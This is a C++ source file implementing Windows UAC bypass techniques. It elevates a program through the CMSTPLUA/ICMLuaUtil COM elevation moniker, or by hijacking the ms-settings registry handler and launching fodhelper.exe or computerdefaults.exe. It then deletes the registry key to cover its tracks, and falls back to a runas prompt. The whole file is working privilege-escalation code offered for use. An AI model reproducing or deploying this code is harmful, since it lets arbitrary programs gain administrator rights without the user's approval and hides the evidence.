#include "uac_bypass.h"
#include <shlobj.h>
#include <shellapi.h>
#include <vector>
#include <thread>
#include <chrono>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")

namespace ACMD {

// ICMLuaUtil COM 接口虚函数表定义 (CLSID_CMSTPLUA)
// CLSID: {3E5FC7F9-9A51-4367-9063-A120244FBEC7}
// IID:   {6EDD6D74-C007-4E75-B76A-E5740995E24C}
static const IID IID_ICMLuaUtil = {
    0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C }
};
static const CLSID CLSID_CMSTPLUA = {
    0x3E5FC7F9, 0x9A51, 0x4367, { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 }
};

MIDL_INTERFACE("6EDD6D74-C007-4E75-B76A-E5740995E24C")
ICMLuaUtil : public IUnknown
{
public:
    virtual HRESULT STDMETHODCALLTYPE SetRegistryStringValue(HKEY hKey, LPCWSTR lpSubKey, LPCWSTR lpValueName, LPCWSTR lpData) = 0;
    virtual HRESULT STDMETHODCALLTYPE GetRegistryStringValue(HKEY hKey, LPCWSTR lpSubKey, LPCWSTR lpValueName, LPWSTR* lpData) = 0;
    virtual HRESULT STDMETHODCALLTYPE DeleteRegistryStringValue(HKEY hKey, LPCWSTR lpSubKey, LPCWSTR lpValueName) = 0;
    virtual HRESULT STDMETHODCALLTYPE DeleteRegistryKey(HKEY hKey, LPCWSTR lpSubKey) = 0;
    virtual HRESULT STDMETHODCALLTYPE LaunchInfSection(LPCWSTR lpInfFile, LPCWSTR lpSectionName, DWORD dwFlags) = 0;
    virtual HRESULT STDMETHODCALLTYPE LaunchInfSectionEx(LPCWSTR lpInfFile, LPCWSTR lpSectionName, DWORD dwFlags) = 0;
    virtual HRESULT STDMETHODCALLTYPE CreateShortcut(LPCWSTR lpShortcutPath, LPCWSTR lpTarget, LPCWSTR lpArguments, LPCWSTR lpDescription, LPCWSTR lpIconPath, int iIconIndex, int nShowCmd) = 0;
    virtual HRESULT STDMETHODCALLTYPE ShellExec(
        LPCWSTR lpFile,
        LPCWSTR lpParameters,
        LPCWSTR lpDirectory,
        ULONG fMask,
        ULONG nShow
    ) = 0;
};

bool UACBypass::IsElevated() {
    BOOL isElevated = FALSE;
    HANDLE hToken = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        TOKEN_ELEVATION elevation;
        DWORD cbSize = sizeof(TOKEN_ELEVATION);
        if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &cbSize)) {
            isElevated = elevation.TokenIsElevated;
        }
        CloseHandle(hToken);
    }
    return isElevated != FALSE;
}

bool UACBypass::BypassViaCMLuaUtil(const std::wstring& exePath, const std::wstring& arguments) {
    HRESULT hr = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    bool coInit = SUCCEEDED(hr);

    BIND_OPTS3 bop = { 0 };
    bop.cbStruct = sizeof(bop);
    bop.dwClassContext = CLSCTX_LOCAL_SERVER;

    WCHAR clsidStr[64] = { 0 };
    StringFromGUID2(CLSID_CMSTPLUA, clsidStr, 64);
    std::wstring moniker = L"Elevation:Administrator!new:" + std::wstring(clsidStr);

    ICMLuaUtil* pCMLuaUtil = nullptr;
    hr = CoGetObject(
        moniker.c_str(),
        &bop,
        IID_ICMLuaUtil,
        reinterpret_cast<void**>(&pCMLuaUtil)
    );

    bool success = false;
    if (SUCCEEDED(hr) && pCMLuaUtil) {
        hr = pCMLuaUtil->ShellExec(
            exePath.c_str(),
            arguments.empty() ? nullptr : arguments.c_str(),
            nullptr,
            SEE_MASK_DEFAULT,
            SW_SHOWNORMAL
        );
        if (SUCCEEDED(hr)) {
            success = true;
        }
        pCMLuaUtil->Release();
    }

    if (coInit) {
        CoUninitialize();
    }
    return success;
}

bool UACBypass::BypassViaRegistryHijack(
    const std::wstring& hijackerExe,
    const std::wstring& targetExePath,
    const std::wstring& arguments
) {
    // 构造命令行
    std::wstring fullCmd = L"\"" + targetExePath + L"\"";
    if (!arguments.empty()) {
        fullCmd += L" " + arguments;
    }

    // 写入注册表 HKCU\Software\Classes\ms-settings\Shell\Open\command
    const wchar_t* subKey = L"Software\\Classes\\ms-settings\\Shell\\Open\\command";
    HKEY hKey = nullptr;
    LONG res = RegCreateKeyExW(
        HKEY_CURRENT_USER,
        subKey,
        0,
        nullptr,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        nullptr,
        &hKey,
        nullptr
    );

    if (res != ERROR_SUCCESS) {
        return false;
    }

    // 设置 DelegateExecute 为空字符串
    RegSetValueExW(hKey, L"DelegateExecute", 0, REG_SZ, (const BYTE*)L"", sizeof(wchar_t));
    // 设置默认键值为目标命令
    RegSetValueExW(
        hKey,
        nullptr,
        0,
        REG_SZ,
        (const BYTE*)fullCmd.c_str(),
        (DWORD)((fullCmd.length() + 1) * sizeof(wchar_t))
    );
    RegCloseKey(hKey);

    // 运行触发 auto-elevate 的系统程序 (如 fodhelper.exe 或 computerdefaults.exe)
    WCHAR sysDir[MAX_PATH] = { 0 };
    GetSystemDirectoryW(sysDir, MAX_PATH);
    std::wstring hijackerPath = std::wstring(sysDir) + L"\\" + hijackerExe;

    SHELLEXECUTEINFOW sei = { sizeof(sei) };
    sei.lpFile = hijackerPath.c_str();
    sei.nShow = SW_HIDE;
    sei.fMask = SEE_MASK_NOCLOSEPROCESS;

    BOOL executed = ShellExecuteExW(&sei);
    if (executed && sei.hProcess) {
        // 等待一小段时间让其拉起
        WaitForSingleObject(sei.hProcess, 3000);
        CloseHandle(sei.hProcess);
    }

    // 清理注册表痕迹
    std::this_thread::sleep_for(std::chrono::milliseconds(500));
    RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\Classes\\ms-settings");

    return executed != FALSE;
}

bool UACBypass::BypassViaFodHelper(const std::wstring& exePath, const std::wstring& arguments) {
    return BypassViaRegistryHijack(L"fodhelper.exe", exePath, arguments);
}

bool UACBypass::BypassViaComputerDefaults(const std::wstring& exePath, const std::wstring& arguments) {
    return BypassViaRegistryHijack(L"computerdefaults.exe", exePath, arguments);
}

bool UACBypass::ElevateAndRelaunch(const std::wstring& arguments) {
    WCHAR modulePath[MAX_PATH] = { 0 };
    GetModuleFileNameW(nullptr, modulePath, MAX_PATH);
    std::wstring exePath = modulePath;

    // 手法 1: ICMLuaUtil COM 对象提权
    if (BypassViaCMLuaUtil(exePath, arguments)) {
        return true;
    }

    // 手法 2: fodhelper.exe 注册表劫持
    if (BypassViaFodHelper(exePath, arguments)) {
        return true;
    }

    // 手法 3: computerdefaults.exe 注册表劫持
    if (BypassViaComputerDefaults(exePath, arguments)) {
        return true;
    }

    // 降级回退方案: ShellExecute runas
    HINSTANCE hInst = ShellExecuteW(
        nullptr,
        L"runas",
        exePath.c_str(),
        arguments.empty() ? nullptr : arguments.c_str(),
        nullptr,
        SW_SHOWNORMAL
    );

    return (reinterpret_cast<INT_PTR>(hInst) > 32);
}

} // namespace ACMD
